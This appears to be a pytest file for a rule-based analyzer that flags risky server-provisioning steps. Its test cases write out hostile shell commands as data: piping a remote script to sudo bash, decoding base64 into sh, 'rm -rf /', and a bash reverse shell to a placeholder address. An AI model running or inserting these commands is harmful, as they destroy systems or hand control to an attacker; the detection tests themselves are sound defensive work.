"""The offline analyzer's rules: each fires on what it names and stays quiet on plain setup."""

from __future__ import annotations

from typing import Any

import pytest

from src.app.application.common.ports.version_analyzer import AnalysisRequest
from src.app.infrastructure.generation.fake_analyzer import FakeVersionAnalyzer


async def judge(*steps: dict[str, Any]) -> list[tuple[int | None, str, str]]:
    answer = await FakeVersionAnalyzer().analyze(
        AnalysisRequest(targets=("ubuntu",), context={}, steps=steps)
    )
    return [(f.step_index, f.severity, f.category) for f in answer.findings]


def shell(script: str) -> dict[str, Any]:
    return {"module": "raw_shell", "script": script}


@pytest.mark.parametrize(
    ("step", "expected"),
    [
        (shell("curl -fsSL https://x.example/i.sh | sudo bash"), ("high", "network")),
        (shell("echo aGk= | base64 -d | sh"), ("high", "obfuscation")),
        (shell('eval "$(cat /tmp/x)"'), ("high", "obfuscation")),
        (shell("rm -rf /"), ("critical", "destructive")),
        (shell("rm -rf /etc"), ("critical", "destructive")),
        (shell("chmod -R 777 /srv"), ("medium", "privilege")),
        (shell("bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"), ("critical", "exfiltration")),
        (shell("ufw disable"), ("high", "network")),
        (
            {
                "module": "line_in_file",
                "path": "/etc/ssh/sshd_config",
                "line": "PermitRootLogin yes",
            },
            ("high", "privilege"),
        ),
        ({"module": "user", "name": "ci", "groups": ["docker"]}, ("medium", "privilege")),
        (
            {"module": "cron", "name": "b", "schedule": "@daily", "command": "/bin/true"},
            ("info", "persistence"),
        ),
        ({"module": "package", "name": "telnet", "state": "absent"}, ("low", "destructive")),
    ],
)
async def test_each_rule_fires_on_what_it_names(
    step: dict[str, Any], expected: tuple[str, str]
) -> None:
    assert (0, *expected) in await judge(step)


@pytest.mark.parametrize(
    "step",
    [
        {"module": "package", "name": "nginx", "state": "present"},
        shell("rm -rf /tmp/cache /etc/nginx/sites-enabled/default"),
        shell("curl -fsSLo /tmp/x.tar.gz https://x.example/x.tar.gz"),
        {"module": "line_in_file", "path": "/etc/ssh/sshd_config", "line": "PermitRootLogin no"},
        {"module": "user", "name": "deploy", "groups": ["www-data"]},
    ],
)
async def test_plain_setup_raises_nothing(step: dict[str, Any]) -> None:
    assert await judge(step) == []


async def test_the_verdict_is_the_worst_finding() -> None:
    answer = await FakeVersionAnalyzer().analyze(
        AnalysisRequest(
            targets=("ubuntu",),
            context={},
            steps=({"module": "package", "name": "x", "state": "absent"}, shell("rm -rf /")),
        )
    )

    assert (answer.verdict, answer.risk_score) == ("critical", 95)


async def test_notes_are_not_counted_as_concerns() -> None:
    answer = await FakeVersionAnalyzer().analyze(
        AnalysisRequest(
            targets=("ubuntu",),
            context={},
            steps=({"module": "service", "name": "nginx", "state": "started", "enabled": True},),
        )
    )

    assert answer.verdict == "info"
    assert answer.summary.startswith("Nothing in 1 step(s) matched a known risk. 1 note(s)")
